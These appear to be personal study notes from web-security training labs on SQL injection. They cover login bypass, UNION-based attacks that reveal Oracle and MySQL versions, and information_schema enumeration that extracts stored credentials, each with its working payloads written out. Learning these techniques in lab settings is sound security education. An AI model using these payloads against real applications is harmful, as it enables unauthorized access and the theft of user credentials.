# SQL Injection (SQLi) - Fundamentals & Database Enumeration

## 📌 What is SQL Injection?
SQL Injection is a vulnerability where an attacker can interfere with the queries that an application makes to its database. It allows attackers to view, modify, or delete data they are not normally able to retrieve, and in some cases, compromise the entire server.

---

## 🧪 Lab 1 & 2: Retrieval of Hidden Data & Login Bypass (Apprentice Level)
**Concept:** Basic authentication bypass and retrieving hidden data using logical operators.
*   **Finding the vulnerability:** Injecting a single quote `'` into the input field to trigger an Internal Server Error.
*   **Payload 1 (Retrieve hidden data):** `' OR 1=1--`
    *   *Logic:* Makes the `WHERE` clause always true, returning all products (even unreleased ones).
*   **Payload 2 (Login Bypass):** `administrator'--`
    *   *Logic:* Comments out the password check portion of the SQL query, logging in as the admin without a password.

---

## 🧪 Lab 3: Querying Database Type & Version on Oracle (Practitioner Level)
**Concept:** Using a `UNION` attack to extract data and learning Oracle-specific syntax.

1.  **Determine Columns:** `ORDER BY 1--`, `ORDER BY 2--` (Error at 3 means 2 columns).
2.  **Find Text Column:** `' UNION SELECT 'abc', NULL FROM dual--`
    *   *Note:* Oracle requires a `FROM` clause, so we use the dummy table `dual`.
3.  **Extract Version:** `' UNION SELECT NULL, banner FROM v$version--`
    *   *Note:* Oracle stores system info in the `v$version` table, and the version string is in the `banner` column.

---

## 🧪 Lab 4: Querying Database Type & Version on MySQL/Microsoft (Practitioner Level)
**Concept:** Extracting version info from MySQL/MSSQL. Unlike Oracle, no `dual` table is required.

1.  **Determine Columns:** `ORDER BY 1--`, `ORDER BY 2--`
2.  **Find Text Column:** `' UNION SELECT 'abc', NULL#` or `' UNION SELECT NULL, 'abc'#`
3.  **Extract Version:** `' UNION SELECT NULL, @@version#` or `' UNION SELECT version(), NULL#`
    *   *Note:* MySQL requires a space after `--` OR the use of `#` for comments. `@@version` or `version()` returns the DB version.

---

## 💡 Key Takeaways & Cheat Sheet
*   **Comment Syntax:**
    *   Oracle: `--`
    *   MySQL: `-- ` (with a space) or `#` (URL encoded as `%23`)
*   **URL Encoding:** Spaces can be encoded as `+` or `%20`. Single quotes `'` are encoded as `%27`.
*   **Database differences:** Always identify the database type first (e.g., Oracle vs MySQL) because payload syntax differs significantly (e.g., dummy tables, version functions).

---

## 🧪 Lab 5: Listing Database Contents on Non-Oracle Databases (Practitioner Level)
**Concept:** Using `information_schema` to enumerate tables, columns, and extract user credentials from MySQL/MSSQL databases.

**1. Determine Columns:**
*   Used `ORDER BY 1--+` and `ORDER BY 2--+`. 
*   *Note:* Error occurred at `3`, meaning there are **2 columns**.
*   *Syntax Note:* Since this is likely MSSQL or MySQL, the comment `#` failed, so we used `--+` (dash, dash, space) to comment out the rest of the query.

**2. Find Text Column:**
*   Payload: `' UNION SELECT 'abc', NULL--+` (or `NULL, 'abc'`)
*   Result: Confirmed which column allows string data. *(Update this line after you test it)*

**3. Enumerate Table Names:**
*   Payload: `' UNION SELECT table_name, NULL FROM information_schema.tables--+`
*   Result: Found a table named `users_xxxxxx` (e.g., `users_vqgqzu`).

**4. Enumerate Column Names:**
*   Payload: `' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name = 'users_xxxxxx'--+`
*   Result: Found columns like `username_yyyy` and `password_zzzz`.

**5. Extract Data & Login:**
*   Payload: `' UNION SELECT username_yyyy, password_zzzz FROM users_xxxxxx--+`
*   Result: Extracted admin credentials and logged in to solve the lab.

 "Both columns returned 'abc', meaning both are text columns."